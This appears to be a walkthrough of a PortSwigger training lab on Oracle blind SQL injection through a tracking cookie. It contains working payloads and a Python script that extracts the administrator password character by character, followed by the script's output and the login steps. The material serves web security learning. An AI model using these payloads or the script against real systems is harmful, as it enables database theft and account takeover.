[Lab: Blind SQL injection with conditional errors](https://portswigger.net/web-security/sql-injection/blind/lab-conditional-errors)  


## Goal

Exploit a conditional error-based SQL Injection vulnerability in the TrackingId cookie to retrieve the administrator's password.

## Steps to Solve

### 1. Identify the SQL Injection
- Open the shop and intercept the request using Burp Suite.
- Modify the `TrackingId` cookie to test true and false conditions.

**Test an Oracle subquery:**
```sql
xyz' ||(SELECT 'Hello' FROM dual) || '
```

**True condition:**
```sql
skBkAgD24Jvwt29z' || (SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE NULL END FROM dual)--  
```

**False condition:**
```sql
skBkAgD24Jvwt29z' || (SELECT CASE WHEN (1=2) THEN TO_CHAR(1/0) ELSE NULL END FROM dual)--  
```

The first query returns an error, while the second does not. This confirms conditional error behavior.

### 2. Determine Password Length
Use the `LENGTH()` function to determine the administrator's password length.

```sql
skBkAgD24Jvwt29z' || (SELECT CASE WHEN (LENGTH((select password from users where username='administrator')) ={i}) THEN TO_CHAR(1/0) ELSE NULL END FROM dual)--  
```

The password length is found to be **20 characters**.

### 3. Automate Password Extraction Using Python
Use the `SUBSTR()` function to determine the administrator's password.

The script:
- Sends SQL injection payloads through the `TrackingId` cookie.
- Tests each password position.
- Checks possible lowercase letters and digits (`a-z`, `0-9`).
- Check the HTTP status codes in Intruder results:  
           1. HTTP 500: The condition is true; the tested character is correct.  
           2. HTTP 200: The condition is false; the tested character is incorrect.  
- Combines the extracted characters to reconstruct the password.

```
skBkAgD24Jvwt29z' || (SELECT CASE WHEN (SUBSTR((SELECT password from users where username='administrator'), {i}, 1) = '{char}') THEN TO_CHAR(1/0) ELSE NULL END FROM dual)--    
```
The password is found to be **7i7bn9tspdo75kbyyw08**.

### 4. Python Code

```
import requests
url = 'https://0a1c005d047365fb8034177400be0092.web-security-academy.net/filter?category=Tech+gifts'
characters = '0123456789abcdefghijklmnopqrstuvwxyz'

def get_length():
    for i in range(1,101):
        cookie = {'TrackingId':'skBkAgD24Jvwt29z', 'session':'IMIEJPGXDVnhMzRckjM1q4Sx59BnikLy'}
        payload = f"' || (SELECT CASE WHEN (LENGTH((select password from users where username='administrator')) ={i}) THEN TO_CHAR(1/0) ELSE NULL END FROM dual)--  "
        cookie['TrackingId'] = cookie['TrackingId'] + payload
        r = requests.get(url,cookies=cookie)
        
        if r.status_code == 500:
            return i

def get_data(length):
    temp = ''
    for i in range(1,length+1):
        for char in characters:
            cookie = {'TrackingId':'skBkAgD24Jvwt29z', 'session':'IMIEJPGXDVnhMzRckjM1q4Sx59BnikLy'}
            payload = f"' || (SELECT CASE WHEN (SUBSTR((SELECT password from users where username='administrator'), {i}, 1) = '{char}') THEN TO_CHAR(1/0) ELSE NULL END FROM dual)--  "
            cookie['TrackingId'] = cookie['TrackingId'] + payload            
            r = requests.get(url,cookies=cookie)
                    
            if r.status_code == 500:
                print('\r' + temp)
                temp += char
                break
    return temp

length = get_length()
print(f"Password Length: {length}")
print("Dumping Data ... Please be Patient...") 
data = get_data(length)
print(f"Got it ! : {data}")

```

### Code Output: 

```
Password Length: 20
Dumping Data ... Please be Patient...

7
7i
7i7
7i7b
7i7bn
7i7bn9
7i7bn9t
7i7bn9ts
7i7bn9tsp
7i7bn9tspd
7i7bn9tspdo
7i7bn9tspdo7
7i7bn9tspdo75
7i7bn9tspdo75k
7i7bn9tspdo75kb
7i7bn9tspdo75kby
7i7bn9tspdo75kbyy
7i7bn9tspdo75kbyyw
7i7bn9tspdo75kbyyw0
Got it ! : 7i7bn9tspdo75kbyyw08
```

### 5. Log in as Administrator
- Open the My Account page.
- Enter the username `administrator`.
- Enter the password `7i7bn9tspdo75kbyyw08`.
- Verify successful access to the administrator account.

## Key Takeaways
- Blind SQL Injection using conditional errors
- Oracle database identification using DUAL
- SQL `LENGTH()` and `SUBSTR()` functions
- Conditional logic using CASE WHEN
- Python automation for password extraction
- HTTP 500 and 200 response analysis

## Lab Information
- **Vulnerability:** Blind SQL Injection
- **Attack Type:** Conditional Error-Based
- **Database:** Oracle
- **Tools:** Burp Suite, Python
- **Target:** TrackingId Cookie
